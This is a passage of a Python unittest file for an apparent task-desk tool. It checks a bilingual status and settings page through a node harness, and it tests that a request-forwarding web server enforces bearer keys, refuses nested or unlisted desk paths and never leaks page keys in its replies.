            self.assertIn(rule, css)
        self.assertNotIn("max-content 1fr", css)

    def test_a_repeated_pending_name_says_it_is_already_used_on_the_page(self):
        self.run_settings_fix_scenario("models-name-pending")

    def test_page_has_no_unused_translation_strings(self):
        self.run_settings_fix_scenario("dead")

    def test_the_outside_page_shows_helpers_effort_read_only_in_both_languages(self):
        self.run_settings_fix_scenario("helpers-effort-outside")

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_status_page_controls_keep_their_api_payloads_and_expanded_tasks(self):
        status = views.status(self.desk)
        status.update(paused="", queued=[{"id": "t0042", "lane": "a", "title": "Queued UI task", "waiting": "paused"}],
                      asks=[{"id": 7, "text": "Please review the account", "note": "Ready now"}])
        waiting = {"id": 17, "state": "waiting", "lane": "a", "target": "push", "base": "alpha",
                   "commit": "a" * 40, "command": "git push origin alpha", "asked": 1,
                   "runs": "in a checkout", "count": 1, "since_release": 0, "checked": 1,
                   "commits": [{"sha": "a" * 40, "subject": "Ready to publish"}], "files_count": 1,
                   "files": ["README.md"]}
        status["releases"] = [waiting, {**waiting, "id": 18, "state": "approved", "what": "approved"}]
        harness = self.tmp / "status-controls-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        replies = {"/api/status": status, "/api/events": [], "/api/task": {"text": "Task detail from API"}}
        for language in ("en", "zh"):
            with self.subTest(language=language):
                result = subprocess.run(["node", str(harness), str(page), "status-controls", language],
                                        input=json.dumps(replies), capture_output=True, text=True, timeout=60)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(json.loads(result.stdout), {"details": True, "asks": True, "releases": True})

    def test_status_omits_section_links_timeline_and_dispatch_in_both_languages(self):
        for releases, asks, providers in (([], [], []), ([{}, {"id": 18, "state": "done", "what": "done"}],
                [{"id": 7, "text": "Review account"}], [{"credit_since": 1700000000}])):
            pages = self.principal_layout_page(releases=releases, asks=asks, providers=providers, scenario="status-sections")
            for language, page in zip(("en", "zh"), pages):
                self.assertEqual(page["first"], "page-head")
                self.assertEqual(page["navs"], 0)
                self.assertNotIn("section-links", page["css"])
                self.assertNotIn("Lanes over the last 24 hours" if language == "en" else "工作线最近 24 小时", page["text"])
                self.assertNotIn("Dispatch control" if language == "en" else "派发任务控制", page["text"])
                self.assertTrue(page["noteBesideMark"])

    def test_status_heading_precedes_principal_block_and_picture_in_both_languages(self):
        pages = self.principal_layout_page(asks=[{"id": 7, "text": "Review account"}])
        for title, page in zip(("Status", "状态"), pages):
            with self.subTest(title=title):
                heading, principal, picture, caption = page["root"]["kids"][:4]
                self.assertEqual(heading["className"], "page-head")
                [h1] = [n for n in self.page_nodes(heading) if n["tag"] == "h1"]
                self.assertEqual(h1["text"], title)
                self.assertEqual(principal["attrs"]["id"], "status-principal")
                self.assertEqual(picture["attrs"]["id"], "status-picture")
                self.assertEqual(caption["className"], "metric-caption")

    def test_status_provider_model_cells_show_only_model_and_effort(self):
        self.desk.set_provider_state("claude", cool_until=now() + 3600, rest_kind="quota",
                                     rest_how="fixed", rest_minutes=30, reason="out of quota (HTTP 429)")
        status = self.picture_status()
        [resting] = status["providers"]
        status["providers"] = [
            {**resting, "name": "ready-example", "model": "small", "effort": "", "problem": "",
             "check": {"ok": True, "detail": "OK", "at": 1700000000}},
            {**resting, "name": "resting-example", "model": "large", "effort": "high"},
        ]
        pages = self.principal_layout_page(options={"/api/status": status})
        for language, page in zip(("en", "zh"), pages):
            with self.subTest(language=language):
                rows = [n["kids"] for n in self.page_nodes(page["root"])
                        if n["tag"] == "tr" and n["kids"][0]["tag"] == "td"]
                self.assertEqual([(row[0]["text"], row[2]["text"]) for row in rows],
                                 [("ready-example", "small"), ("resting-example", "large · high")])
                self.assertEqual(rows[0][3]["text"], "ready" if language == "en" else "可用")
                self.assertIn("resting until" if language == "en" else "休息到", rows[1][3]["text"])

    def test_status_task_sections_appear_only_when_they_have_rows(self):
        sections = (("queued", "queued"), ("merging", "merge"), ("review", "review"))
        status = self.picture_status()
        for active in (None, "queued", "merging", "review"):
            for field, _ in sections:
                status[field] = ([{"id": "t0042", "lane": "a", "title": f"Example {field}", "waiting": "busy"}]
                                 if field == active else [])
            pages = self.principal_layout_page(options={"/api/status": status})
            for language, page in zip(("en", "zh"), pages):
                with self.subTest(active=active, language=language):
                    root = page["root"]
                    panels = {n["attrs"].get("id"): n for n in root["kids"]}
                    pipeline = {n["attrs"]["data-pipeline-step"]: n["attrs"]["data-count"]
                                for n in self.page_nodes(panels["status-picture"])
                                if "data-pipeline-step" in n["attrs"]}
                    for field, step in sections:
                        panel = f"status-{field}"
                        self.assertEqual(pipeline[step], "1" if field == active else "0")
                        if field == active:
                            [_, row] = [n for n in self.page_nodes(panels[panel]) if n["tag"] == "tr"]
                            self.assertEqual(row["kids"][2]["text"], f"Example {field}")
                        else:
                            self.assertNotIn(panel, panels)
                    empty = "No tasks in progress" if language == "en" else "当前没有进行中的任务"
                    self.assertEqual(root["text"].count(empty), int(active is None))

    def test_phone_header_scrolls_one_tab_row_and_settings_footer_fits_contents(self):
        for page in self.principal_layout_page():
            css = page["css"]
            narrow = re.search(r"@media \(max-width:860px\)\s*\{(.*?)\n\}", css, re.S)[1]
            self.assertRegex(narrow, r"#tabs\s*\{[^}]*grid-row:1;[^}]*flex-wrap:nowrap")
            self.assertRegex(css, r"#tabs\s*\{[^}]*overflow-x:auto")
            phone = re.search(r"@media \(max-width:640px\)\s*\{\s*header(.*?)\n\}", css, re.S)[1]
            self.assertRegex(phone, r"\.settings-footer\s*\{[^}]*display:grid;[^}]*grid-template-columns:repeat\(2,minmax\(0,1fr\)\)")
            self.assertRegex(phone, r"\.settings-footer \.save-state\s*\{[^}]*grid-column:1 / -1")
            # The 320x568 English browser case needed 20 px less space above the first field
            # to clear the save bar. Keep these compact gaps until that layout is replaced.
            for selector, gap in ((".settings-head", "margin-bottom:8px"),
                                  (".settings-layout", "gap:8px"),
                                  (".settings-group .group-head", "margin-bottom:4px"),
                                  (".settings-group .card-head", "margin-bottom:6px")):
                rule = re.search(re.escape(selector) + r"\s*\{([^}]+)\}", phone)
                self.assertIsNotNone(rule)
                self.assertIn(gap, rule[1])

    def test_phone_header_keeps_the_desk_name(self):
        for page in self.principal_layout_page():
            css = page["css"]
            phone = re.search(r"@media \(max-width:640px\)\s*\{\s*header(.*?)\n\}", css, re.S)[1]
            self.assertNotRegex(phone, r"\.brand-label\s*\{[^}]*display:none")
            self.assertNotRegex(phone, r"\.brand-caption\s*\{[^}]*display:none")
            self.assertRegex(phone, r"#title \.brand-name\s*\{[^}]*display:none")
            # the name's cap leaves the tab strip at least 190 px at 390 px (measured: 36vw left it 137 px, 20vw 183)
            cap = re.search(r"#title\s*\{[^}]*max-width:(\d+)vw", phone)
            self.assertIsNotNone(cap)
            self.assertLessEqual(int(cap[1]), 18)
            self.assertRegex(css, r"\.brand-caption\s*\{[^}]*overflow:hidden;[^}]*text-overflow:ellipsis")

    def test_principal_nothing_waiting_preserves_existing_page_order(self):
        for page in self.principal_layout_page(releases=[{"state": "done", "what": "done"}]):
            children = page["root"]["kids"]
            self.assertEqual(children[0]["className"], "page-head")
            self.assertEqual(children[1]["attrs"].get("id"), "status-picture")
            self.assertEqual(children[2]["className"], "metric-caption")
            self.assertEqual(children[3]["className"], "metric-grid")
            self.assertEqual(children[4]["attrs"].get("id"), "status-principal")
            self.assertFalse(any("data-principal-request" in n["attrs"] for n in self.page_nodes(page["root"])))
            self.assertIn("#17", children[4]["text"])
            self.assertNotIn("Closed request", children[4]["text"])

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_dates_and_lane_start_follow_page_language(self):
        status = views.status(self.desk)
        status["lanes"] = [{"name": "a", "providers": []}]
        status["running"] = [{"id": "t0042", "lane": "a", "title": "Task", "minutes": 0, "limit_min": 240}]
        harness = self.tmp / "page-time-language.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        for language, browser, date, start in (
                ("zh-CN", "en", "2026/10/23 18:56:17", "开始 18:56"),
                ("en", "zh-CN", "10/23/2026, 6:56:17 PM", "Started 06:56 PM")):
            with self.subTest(language=language, browser=browser):
                replies = {"/api/status": status, "/api/events": [{"ts": 1792781777, "event": "example"}],
                           "pagePreferences": {"local": {"hansa.language": language}},
                           "pageClock": {"now": "2026-10-23T18:56:17Z", "browserLanguage": browser}}
                result = subprocess.run(["node", str(harness), str(page), "page-time-language", browser],
                                        input=json.dumps(replies), capture_output=True, text=True, timeout=60,
                                        env={**os.environ, "TZ": "UTC"})
                self.assertEqual(result.returncode, 0, result.stderr)
                shown = json.loads(result.stdout)
                self.assertEqual(shown["language"], language)
                with self.subTest(field="date"):
                    self.assertEqual(shown["date"], date)
                with self.subTest(field="lane start"):
                    self.assertEqual(shown["start"], start)

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_page_money_uses_us_dollars_in_both_languages_without_changing_data(self):
        amounts = [0, 1.5, 305.31, 2.346, 1000, 0.004]
        aggregate = lambda amount: {"tokens": 100, "usd": amount, "unpriced_tokens": 0}
        categories = ("seat", "day", "model", "lane", "provider", "task")
        report = {"total": aggregate(305.31), "unpriced_models": [],
                  "by": {category: {"2026-10-21" if category == "day" else category: aggregate(amount)}
                         for category, amount in zip(categories, amounts)},
                  "rows": [{"day": "2026-10-21", "usd": 2.346}]}
        status = views.status(self.desk)
        status["last_24h"]["worker_usd"] = 305.31
        public = public_settings(self.desk)
        public["settings"]["prices"]["example-model"] = {"in": 1.5, "out": 2.346}
        harness = self.tmp / "currency-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        for language, currency in (("en", "USD"), ("zh", "美元")):
            with self.subTest(language=language):
                result = subprocess.run(["node", str(harness), str(page), "currency", language],
                                        input=json.dumps({"/api/status": status, "/api/events": [],
                                                          "/api/cost": report, "/api/settings": public}),
                                        capture_output=True, text=True, timeout=60)
                self.assertEqual(result.returncode, 0, result.stderr)
                output = json.loads(result.stdout)
                self.assertIn("US$305.31", output["status"])
                self.assertIn("US$305.31", output["cost"])
                self.assertEqual([table["amounts"] for table in output["tables"]],
                                 [[f"US${amount:.2f}"] for amount in amounts])
                for table in output["tables"]:
                    self.assertIn(currency, table["heading"])
                currency_notes = [note for note in output["notes"] if currency in note]
                self.assertEqual(len(currency_notes), 3)  # total note, estimate explanation and daily chart note
                self.assertFalse(any("USD" in note for note in output["notes"]) if language == "zh"
                                 else any("Dollars" in note for note in output["notes"]))
                for units in output["priceUnits"]:
                    self.assertIn(currency, units)
                    self.assertIn("百万" if language == "zh" else "million", units)
                csv_rows = list(csv.DictReader(io.StringIO(output["csv"])))
                self.assertEqual(csv_rows[0]["usd"], "2.346")
                self.assertEqual(output["posted"]["settings"]["prices"], public["settings"]["prices"])

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_work_history_page_translates_counts_periods_and_exports(self):
        report = {"total": {"tokens": 10, "usd": 1}, "by": {}, "rows": [], "unpriced_models": [],
                  "work": {"finished": 11, "merged": 4, "merged_first_try": 3, "failed": 3, "verifications": 4,
                           "held": 3, "did_not_hold": 1, "unsure": 0, "verdicts": 4, "releases_asked": 3,
                           "releases_out": 1, "usd_per_merged": 1.5, "worker_hours": 12.5,
                           "coordinator_turns": 42, "coordinator_hours": 3.25}}
        harness = self.tmp / "work-history-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        for language in ("en", "zh"):
            with self.subTest(language=language):
                result = subprocess.run(["node", str(harness), str(page), "cost-history", language],
                                        input=json.dumps({"/api/cost": report}), capture_output=True, text=True, timeout=60)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(json.loads(result.stdout), {"ok": True})
        for period in (90, "all"):
            output = self.page_preferences(actions=[{"tab": "cost"}, {"period": period}, {"reload": True}])
            self.assertEqual(output["snapshots"][-1]["period"], str(period))

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_work_chart_and_approximate_lines_render_in_both_languages_with_focus_text(self):
        ended = time.time() - 60
        tid = self.desk.new_task("Work with a size")
        self.desk.update(tid, state="merged", finished=ended, merged=ended,
                         stat="1 file changed, 12 insertions(+), 3 deletions(-)")
        missing = self.desk.new_task("Work without a size")
        self.desk.update(missing, state="merged", finished=ended, merged=ended)
        harness = self.tmp / "work-chart-page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        for days in (7, 90, None):
            report = cost.report(self.desk, days)
            for language in ("en", "zh"):
                with self.subTest(days=days, language=language):
                    result = subprocess.run(["node", str(harness), str(page), "work-chart", language],
                                            input=json.dumps({"/api/cost": report}), capture_output=True, text=True, timeout=60)
                    self.assertEqual(result.returncode, 0, result.stderr)
                    output = json.loads(result.stdout)
                    expected = ("每日工作" if days == 7 else "每周工作") if language == "zh" else ("Daily work" if days == 7 else "Weekly work")
                    self.assertEqual(output["charts"], ["每日折算金额" if language == "zh" else "Daily estimated value", expected])
                    self.assertEqual(output["name"], expected)
                    self.assertEqual(len(output["bars"]), len(report["work_chart"]["buckets"]))
                    if days == 7:
                        self.assertEqual(len(output["bars"]), 7)
                    for bar, bucket in zip(output["bars"], report["work_chart"]["buckets"]):
                        self.assertIn(bucket["range"], bar["label"])
                        self.assertIn(("完成的任务" if language == "zh" else "Tasks finished") + f": {bucket['finished']}", bar["label"])
                        self.assertIn(("合并的任务" if language == "zh" else "Tasks merged") + f": {bucket['merged']}", bar["label"])
                        self.assertEqual(bar["title"], bar["label"])
                        self.assertEqual(bar["text"], bar["label"])
                        self.assertEqual(bar["tabindex"], "0")
                        self.assertTrue(bar["focused"])
                        if not bucket["finished"] and not bucket["merged"]:
                            self.assertEqual(bar["style"], "height:0%")
                    self.assertIn(".work-chart-track:hover .work-chart-tooltip", output["css"])
                    self.assertIn(".work-chart-track:focus .work-chart-tooltip", output["css"])
                    for label in (("约增加行数", "约删除行数", "未计入 1 个") if language == "zh"
                                  else ("Approx. lines added", "Approx. lines removed", "1 merged task", "recorded change size omitted")):
                        self.assertIn(label, output["text"])
                    self.assertIn("≈ 12", output["text"])
                    self.assertIn("≈ 3", output["text"])

    @unittest.skipUnless(shutil.which("node"), "needs node to run the page's script")
    def test_the_settings_page_renders_a_desk_with_long_commands_and_old_entries(self):
        self.long_command_release_desk()
        self.assertEqual(self.page_save(lambda s: s["releases_without_asking"].append({"lane": "a", "target": "shop-test"})),
                         {"ok": True, "problems": []})
        harness = self.tmp / "page.js"
        harness.write_text(self.PAGE_HARNESS)
        page = Path(__file__).resolve().parent.parent / "hansa" / "ui.html"
        r = subprocess.run(["node", str(harness), str(page), "ticks"], input=json.dumps({"/api/settings": public_settings(self.desk)}),
                           capture_output=True, text=True, timeout=60)
        self.assertEqual(r.returncode, 0, r.stderr)
        out = json.loads(r.stdout)
        # every target each lane has, then each old entry, ticked as saved; the old ones said as such
        self.assertEqual([(x["lane"], x["target"], x["ticked"]) for x in out["ticks"]],
                         [("a", "shop-test", True), ("a", "github", False), ("a", "", True), ("b", "", True), ("c", "", True)])
        gone = {x["lane"]: x["text"] for x in out["ticks"] if x["target"] == ""}
        for lane in "abc":
            self.assertIn("no lane has this release target now", gone[lane])
        self.assertIn("its command then: make deploy", gone["b"])
        self.assertIn("its command then was not recorded", gone["a"])
        self.assertNotIn("no lane has", next(x["text"] for x in out["ticks"] if x["target"] == "shop-test"))
        # a click on the first tick unticks it alone
        self.assertEqual([listed for listed in out["after"] if isinstance(listed, dict) and listed.get("target") == "shop-test"], [])
        self.assertEqual(len(out["after"]), 3)

    # -- stopping a release (hansa release --stop; Stop on the page) ----------------------------------------------
    def test_the_pages_stop_button(self):
        from hansa import release
        ui = (Path(__file__).resolve().parent.parent / "hansa" / "ui.html").read_text()
        for x in ("releaseStop:", "releaseStopReason:", "releaseStopNote:"):
            self.assertEqual(ui.count(x), 2, x)
        self.assertIn('"/api/release/stop"', ui)
        self.assertIn("should handle TERM", ui)
        skip_unless_ports(self)
        self.with_release("true")
        self.hansa("release", "a")
        r = release.get(self.desk, 1)
        self.assertEqual(release.answer(self.desk, 1, True, "", r["commit"], r["command"]), {"ok": True})
        httpd = start_web(self.desk, "127.0.0.1", 0)
        base, tok = f"http://127.0.0.1:{httpd.server_address[1]}", self.desk.web_token()

        def post(body):
            req = urllib.request.Request(f"{base}/api/release/stop", data=json.dumps(body).encode(),
                                         headers={"Content-Type": "application/json", "X-Hansa": "1",
                                                  "Authorization": "Bearer " + tok})
            with urllib.request.urlopen(req) as resp:
                return json.load(resp)
        try:
            self.assertEqual(post({"id": 1, "reason": "wrong night"}), {"ok": True, "state": "stopped"})
            self.assertFalse(post({"id": 1})["ok"])
        finally:
            httpd.shutdown()
            httpd.server_close()
        r = release.get(self.desk, 1)
        self.assertEqual((r["state"], r["stopped_by"], r["stop_reason"]), ("stopped", "page", "wrong night"))

    # -- what an alert asks of the principal, who reads it on a phone in the alert language ---------------------------

    def test_page_refuses_all_todo_writes_open_or_closed(self):
        self.desk.add_ask("Review <b>x</b>", why="Only the principal has access", holds=True)
        headers = {"Authorization": "Bearer " + self.desk.web_token(), "X-Hansa": "1"}
        for closed in (False, True):
            if closed:
                self.hansa_out("ask", "--close", "1", "Access granted")
            before = self.desk.asks_path.read_bytes(), self.desk.events_path.read_bytes()
            for path in ("/api/ask/close", "/api/ask/answer", "/api/ask", "/api/todos", "/api/todos/close"):
                code, _, _ = self.web_request(path, method="POST", headers=headers,
                    data=json.dumps({"id": 1, "text": "new", "answer": "Yes", "outcome": "Done"}).encode())
                self.assertEqual(code, 404)
                self.assertEqual((self.desk.asks_path.read_bytes(), self.desk.events_path.read_bytes()), before)


class ForwardedDeskRequestTest(DeskCase):
    PASSED_HEADERS = {
        "Content-Type", "Content-Encoding", "Content-Length", "Vary", "ETag", "Cache-Control",
        "X-Content-Type-Options", "Content-Security-Policy", "Content-Disposition", "Referrer-Policy", "X-Hansa-Serve",
    }

    class Wire:
        def __init__(self, data):
            self.input, self.output = io.BytesIO(data), io.BytesIO()

        def makefile(self, *args):
            return self.input

        def sendall(self, data):
            self.output.write(data)

    def setUp(self):
        super().setUp()
        self.target = self.other_desk("target")
        self.path = "/d/" + views._desk_id(self.target.root)
        self.target_key = self.target.web_token()
        self.key_file = self.target.state_dir / "web-token"
        self.record_address("127.0.0.1", 8766)
        self.lock = cli.hold_server_lock(self.target)
        self.assertIsNotNone(self.lock)
        self.addCleanup(self.lock.close)
        self.handler = self.web_handler(self.desk)
        self.handler.date_time_string = lambda *args: "Thu, 01 Jan 1970 00:00:00 GMT"
        self.front_key = self.desk.web_token()
        self.account_key = account_web_token_file().read_text()
        self.auth = {"Authorization": "Bearer " + self.account_key}

    def record_address(self, host, port):
        (self.target.state_dir / "web-host").write_text(host)
        (self.target.state_dir / "web-port").write_text(str(port))
        write_json(self.target.state_dir / "serve-code",
                   {"pid": os.getpid(), "build": "target-build", "page_prefix_version": 1})

    def listen_on_target(self):
        server = start_web(self.target, "127.0.0.1", 0)
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        self.record_address("127.0.0.1", server.server_port)
        return server

    def response(self, data):
        response = http.client.HTTPResponse(self.Wire(data))
        response.begin()
        return response

    def exchange(self, path, *, method="GET", headers=None, data=b"", handler=None):
        headers = {"Host": "localhost", **(headers or {})}
        head = "".join(f"{name}: {value}\r\n" for name, value in headers.items() if value is not None)
        wire = self.Wire(f"{method} {path} HTTP/1.1\r\n{head}\r\n".encode() + data)
        (handler or self.handler)(wire, ("127.0.0.1", 12345), unittest.mock.Mock())
        reply = wire.output.getvalue()
        self.assertFalse(any(key.encode() in reply for key in (self.account_key, self.target_key, self.front_key)),
                         "reply exposes a page key")
        return reply

    def request(self, path, **kwargs):
        with self.response(self.exchange(path, **kwargs)) as response:
            return response.status, response.read(), dict(response.getheaders())

    def post(self, path, *, data=b"{}", headers=None, handler=None):
        return self.request(path, method="POST", data=data, handler=handler, headers={
            **self.auth, "X-Hansa": "1", "Content-Length": str(len(data)), **(headers or {})})

    def forward(self, method, route, *, headers=None, handler=None):
        send = self.post if method == "POST" else self.request
        return send(self.path + route, headers={**self.auth, **(headers or {})}, handler=handler)

    def unread_post(self, path, *, headers=None, handler=None):
        def no_body_reads(data):
            wire = ForwardedDeskRequestTest.Wire(data)
            wire.input.read = unittest.mock.Mock(side_effect=AssertionError("reads a refused POST's body"))
            return wire

        following = b"GET / HTTP/1.1\r\nHost: localhost\r\n\r\n"
        with unittest.mock.patch.object(self, "Wire", side_effect=no_body_reads):
            reply = self.exchange(path, method="POST", data=following, handler=handler, headers={
                **self.auth, "X-Hansa": "1", "Content-Length": str(len(following)), "Expect": "100-continue",
                **(headers or {})})
        self.assertEqual(reply.count(b"HTTP/1.1 "), 1)
        self.assertNotIn(b"100 Continue", reply)
        with self.response(reply) as response:
            self.assertEqual(response.getheader("Connection"), "close")
            self.assertEqual(response.getheader("X-Hansa-Serve"), "1")
            return response.status, response.read(), dict(response.getheaders())

    def fake_reply(self, body=b"target reply", *, status=200, headers=None):
        if headers is None:
            headers = {"X-Hansa-Serve": "1", "Content-Type": "text/plain", "Content-Length": str(len(body))}
        head = "".join(f"{name}: {value}\r\n" for name, value in headers.items())
        return unittest.mock.patch.object(web.http.client, "HTTPConnection", **{
            "return_value.getresponse.side_effect":
                lambda: self.response(f"HTTP/1.1 {status} Test\r\n{head}\r\n".encode() + body)
        })

    def assert_problem(self, status, code, reply):
        actual, data, headers = reply
        self.assertEqual((actual, headers["X-Hansa-Serve"]), (status, "1"))
        self.assertEqual(headers["Content-Type"], "application/json; charset=utf-8")
        self.assertEqual(headers["Referrer-Policy"], "no-referrer")
        problem = json.loads(data)
        self.assertEqual((problem["ok"], problem["code"]), (False, code))
        line, = problem["problems"]
        self.assertTrue(line and len(line.splitlines()) == 1)

    def test_desks_api_refuses_missing_or_wrong_key_like_other_reads(self):
        refused = self.request("/api/status")
        self.assertEqual(refused[0], 403)
        with unittest.mock.patch.object(views, "desks", side_effect=AssertionError("reads desks")), \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("reads IDs")):
            for key in (None, "wrong", self.target_key):
                headers = {} if key is None else {"Authorization": "Bearer " + key}
                self.assertEqual(self.request("/api/desks", headers=headers), refused)

    def test_desks_api_desk_key_returns_an_empty_list(self):
        with unittest.mock.patch.object(views, "desks", side_effect=AssertionError("reads desks")), \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("reads IDs")):
            code, body, _ = self.request("/api/desks", headers={"Authorization": "Bearer " + self.front_key})
        self.assertEqual((code, json.loads(body)), (200, {"account": False, "desks": []}))

    def test_desks_api_account_key_returns_desk_rows_without_addresses_keys_or_writes(self):
        unreadable = self.other_desk("unreadable")
        unreadable_key = unreadable.web_token()
        write_json(unreadable.asks_path, {"requests": []})
        linked = self.other_desk("linked")
        (linked.state_dir / "web-token").symlink_to(account_web_token_file())
        (linked.state_dir / "web-port").write_text("8767")
        write_json(linked.state_dir / "serve-code", {"pid": os.getpid(), "build": "linked-build",
                                                     "page_prefix_version": 1})
        lock = cli.hold_server_lock(linked)
        self.assertIsNotNone(lock)
        self.addCleanup(lock.close)
        self.target.new_task("Queued work", state="queued")
        provider_key = "fixture-provider-key"
        self.target.key_file("claude").write_text(provider_key)

        folders = [d.root for d in (self.desk, self.target, unreadable, linked)]

        def snapshot():
            files = {}
            for folder in [*folders, up.desks_file().parent]:
                for path in (folder, *folder.rglob("*")):
                    info = path.lstat()
                    contents = path.read_bytes() if stat.S_ISREG(info.st_mode) else None
                    files[path] = (info.st_mode, info.st_mtime_ns, info.st_ctime_ns, contents)
            return files

        before = snapshot()
        expected = views.desks()
        with unittest.mock.patch.object(Desk, "web_token", side_effect=AssertionError("writes a key")):
            code, body, _ = self.request("/api/desks", headers=self.auth)
        self.assertEqual(code, 200)
        self.assertTrue(snapshot() == before, "desk or account files changed")
        self.assertFalse(any(key.encode() in body for key in (unreadable_key, provider_key)), "reply exposes a key")
        answer = json.loads(body)
        self.assertEqual(answer, {
            "account": True, "here": dict(views.listed_desk_ids())[self.desk.root], "problem": expected["problem"],
            "desks": [{k: v for k, v in row.items() if k != "address"} for row in expected["desks"]],
        })
        self.assertEqual([row["desk"] for row in answer["desks"]], list(map(str, folders)))
        _, target, problem, link = answer["desks"]
        self.assertEqual((target["waiting"], target["pass"]), (1, {"ok": True}))
        self.assertEqual(set(problem), {"desk", "problem"})
        self.assertIn("cannot read its records", problem["problem"])
        self.assertEqual(link["pass"], {"ok": False, "why": "not_ours"})

    def test_desks_api_unlisted_server_has_null_here_and_reports_an_unreadable_list(self):
        unlisted = self.other_desk("unlisted", listed=False)
        handler = self.web_handler(unlisted)
        code, body, headers = self.request("/api/desks", headers=self.auth, handler=handler)
        self.assertEqual(code, 200)
        answer = json.loads(body)
        self.assertIsNone(answer["here"])
        self.assertEqual([row["desk"] for row in answer["desks"]], [str(self.desk.root), str(self.target.root)])

        up.desks_file().write_text("not JSON")
        code, body, changed = self.request("/api/desks", handler=handler,
                                           headers={**self.auth, "If-None-Match": headers["ETag"]})
        self.assertEqual((code, json.loads(body)), (200, {"account": True, "here": None, "desks": [],
                                                         "problem": views.desks()["problem"]}))
        self.assertIn("cannot read the account's list of desks", json.loads(body)["problem"])
        self.assertNotEqual(changed["ETag"], headers["ETag"])

    def test_desks_api_reads_from_outside_with_gzip_and_a_weak_etag(self):
        code, plain, headers = self.request("/api/desks", headers=self.auth)
        self.assertEqual(code, 200)
        tag = headers["ETag"]
        self.assertTrue(tag.startswith('W/"'))
        wide = self.web_handler(self.desk, cli.serve_host("outside:0.0.0.0"))
        for handler, origin in ((self.handler, {"Forwarded": "for=192.0.2.1"}), (wide, {})):
            with self.subTest(outside=origin or "wide bind"):
                auth = {**self.auth, **origin, "Accept-Encoding": "gzip"}
                code, body, headers = self.request("/api/desks", headers=auth, handler=handler)
                self.assertEqual((code, headers["Content-Encoding"], gzip.decompress(body)), (200, "gzip", plain))
                self.assertEqual((headers["Cache-Control"], headers["Vary"], headers["ETag"]),
                                 ("no-store", "Accept-Encoding", tag))
                code, body, headers = self.request("/api/desks", handler=handler,
                                                   headers={**auth, "If-None-Match": tag})
                self.assertEqual((code, body, headers["ETag"]), (304, b"", tag))

    def test_forwarded_desks_api_sees_only_the_targets_desk_key(self):
        target = self.web_handler(self.target)
        with self.fake_reply() as connect, \
                unittest.mock.patch.object(views, "desks", side_effect=AssertionError("reads desks")):
            conn = connect.return_value

            def target_reply():
                method, path = conn.putrequest.call_args.args
                headers = dict(call.args for call in conn.putheader.call_args_list)
                return self.response(self.exchange(path, method=method, headers=headers, handler=target))

            conn.getresponse.side_effect = target_reply
            # The front uses the target's desk key. The page asks its front at the root for the account list.
            code, body, _ = self.forward("GET", "/api/desks")
            self.assertEqual((code, json.loads(body)), (200, {"account": False, "desks": []}))

    def test_desk_path_redirects_to_slash_without_a_key(self):
        with self.fake_reply() as connect:
            for path in (self.path, "/d/unlisted"):
                with self.subTest(path=path):
                    status, body, headers = self.request(path + "?keep=%2f")
                    self.assertEqual((status, body, headers["Location"]), (302, b"", path + "/?keep=%2f"))
                    self.assertEqual(headers["X-Hansa-Serve"], "1")
            connect.assert_not_called()

    def test_desk_shell_goes_to_the_target_root_without_a_key(self):
        with self.fake_reply(b"<html>Target page</html>") as connect:
            reply = self.request(self.path + "/?keep=%2f", headers={"Authorization": "Bearer browser-key"})
            self.assertEqual(reply[:2], (200, b"<html>Target page</html>"))
            conn = connect.return_value
            conn.putrequest.assert_called_once_with("GET", "/?keep=%2f", skip_host=True, skip_accept_encoding=True)
            self.assertIn(unittest.mock.call("Authorization", "Bearer " + self.target_key), conn.putheader.call_args_list)

    def test_unknown_and_unavailable_desk_shells_give_the_same_plain_404(self):
        with self.fake_reply() as connect:
            unknown = self.request("/d/unlisted/")
            self.assertEqual(unknown[0], 404)
            self.assertEqual(unknown[2]["Content-Type"], "text/plain; charset=utf-8")
            self.assertEqual(unknown[2]["X-Hansa-Serve"], "1")
            self.lock.close()
            self.assertEqual(self.request(self.path + "/", headers=self.auth), unknown)
            self.assertEqual(self.request("/d/" + views._desk_id(self.desk.root) + "/"), unknown)
            connect.assert_not_called()

    def test_desk_api_requires_the_account_key_before_looking_up_the_route(self):
        with self.fake_reply() as connect, \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("unkeyed lookup")):
            refused = self.request("/api/status")
            self.assertEqual(refused[0], 403)
            self.assertEqual(refused[2]["X-Hansa-Serve"], "1")
            for key in (None, self.desk.web_token(), self.target_key, "wrong"):
                headers = {} if key is None else {"Authorization": "Bearer " + key}
                for path in (self.path + "/api/status", "/d/unknown/d/another/", "/d/unknown/api/status"):
                    self.assertEqual(self.request(path, headers=headers), refused)

            # Neither a query parameter nor a second Authorization header supplies the account key.
            self.assertEqual(self.request(self.path + "/api/status?t=" + self.account_key), refused)
            raw = self.exchange(self.path + "/api/status", headers={
                "Authorization": "Bearer wrong", "authorization": "Bearer " + self.account_key})
            with self.response(raw) as response:
                self.assertEqual(response.status, 403)
            connect.assert_not_called()

    def test_desk_api_refuses_a_nested_desk_path(self):
        with self.fake_reply() as connect, \
                unittest.mock.patch.object(views, "listed_desk_ids", side_effect=AssertionError("nested lookup")):
            for path in (self.path + "/d/another/", self.path + "///d/another/", "/d/unknown/d/another/"):
                status, _, headers = self.request(path, headers=self.auth)
                self.assertEqual((status, headers["X-Hansa-Serve"]), (404, "1"))
            connect.assert_not_called()

